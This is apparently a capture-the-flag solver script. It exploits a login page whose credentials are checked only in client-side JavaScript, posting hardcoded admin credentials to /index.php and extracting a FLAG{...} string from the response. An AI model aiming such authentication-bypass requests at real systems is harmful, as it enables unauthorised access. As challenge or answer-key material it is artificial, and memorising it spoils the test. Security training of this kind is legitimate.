import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# credentials are only checked client-side in JS (admin:sup3rsecr3t); the server prints the flag for any POSTed username
body = urllib.request.urlopen(base + '/index.php', urllib.parse.urlencode({'username': 'admin', 'password': 'sup3rsecr3t', 'login': ''}).encode()).read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
